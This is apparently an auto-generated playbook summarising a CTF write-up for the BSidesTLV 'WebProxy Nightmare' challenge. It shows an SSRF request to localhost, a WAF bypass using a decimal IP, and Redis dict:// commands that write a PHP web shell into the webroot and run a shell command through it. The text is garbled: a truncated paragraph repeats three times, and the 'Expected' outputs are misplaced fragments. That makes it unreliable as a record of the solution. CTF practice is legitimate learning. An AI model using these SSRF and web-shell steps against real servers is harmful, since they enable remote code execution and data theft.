# WebProxy Nightmare

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-9DC8504A1E70547E`
> Repository: Dvd848/CTFs
> Original path: 2020_BSidesTLV/WebProxy_Nightmare.md
> Source: https://github.com/Dvd848/CTFs/blob/eaad41f2cb9679fd9be8ce6ab36018ec48008228/2020_BSidesTLV/WebProxy_Nightmare.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `general`
**Platform:** 2020 BSidesTLV
**Difficulty:** 

## Description

I have implemented WAF! but again all my data is leaking! HELP ME URL: http://webproxy2.ctf.bsidestlv.com:8002/?csurl=https://gdpr-info.eu/ Note: please include the BSidesTLV cookie

## Concept

I have implemented WAF! but again all my data is leaking! HELP ME URL: http://webproxy2.ctf.bsidestlv.com:8002/?csurl=https://gdpr-info.eu/ Note: please include the BSidesTLV cookie

## Objective

Reproduce the documented solution for WebProxy Nightmare and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Solution
- Solution (command 2)
- Solution (command 3)

## Tools

curl, python

## Phases

### exploitation: Solution

This is the follow-up challenge for WebProxy. Again, we start by changing the csurl parameter to localhost: As a response, we get a table with the following content: We should probably try to see what happens when we run our original solution on the new server (after changing the IP address): So there's a WAF here blocking access to the Redis server. Turns out we can easily bypass it by changing the IP address. One methods is using a decimal representation of the IP address: Output: Another opti

```bash
root@kali:/media/sf_CTFs/bsidestlv/WebProxy_Nightmare# curl http://webproxy2.ctf.bsidestlv.com:8002/?csurl=http://127.0.0.1
```

**Expected:** Output: Another option is to use a DNS mapping service such as 1u.

### exploitation: Solution (command 2)

This is the follow-up challenge for WebProxy. Again, we start by changing the csurl parameter to localhost: As a response, we get a table with the following content: We should probably try to see what happens when we run our original solution on the new server (after changing the IP address): So there's a WAF here blocking access to the Redis server. Turns out we can easily bypass it by changing the IP address. One methods is using a decimal representation of the IP address: Output: Another opti

```bash
root@kali:/media/sf_CTFs/bsidestlv/WebProxy_Nightmare# python3 solve.py
Sending request to: 'dict://{target_ip}:6379/CONFIG SET dir /var/www/html'
Sending request to: 'dict://{target_ip}:6379/CONFIG SET dbfilename shell.php'
Sending request to: 'dict://{target_ip}:6379/SET mykey2 ""'
Sending request to: 'dict://{target_ip}:6379/SAVE'
Sending request to: 'http://{target_ip}:80/shell.php?command=cat $(find / -name flag.txt)'
BLOCKED BY WAF!
```

**Expected:** Output: Another option is to use a DNS mapping service such as 1u.

### exploitation: Solution (command 3)

This is the follow-up challenge for WebProxy. Again, we start by changing the csurl parameter to localhost: As a response, we get a table with the following content: We should probably try to see what happens when we run our original solution on the new server (after changing the IP address): So there's a WAF here blocking access to the Redis server. Turns out we can easily bypass it by changing the IP address. One methods is using a decimal representation of the IP address: Output: Another opti

```python
IP_ADDR = int(ipaddress.ip_address('{target_ip}'))
```

**Expected:** Output: Another option is to use a DNS mapping service such as 1u.

## Source

- Repository: `Dvd848/CTFs`
- Path: `2020_BSidesTLV/WebProxy_Nightmare.md`
- Commit: `eaad41f2cb9679fd9be8ce6ab36018ec48008228`
- URL: https://github.com/Dvd848/CTFs/blob/eaad41f2cb9679fd9be8ce6ab36018ec48008228/2020_BSidesTLV/WebProxy_Nightmare.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
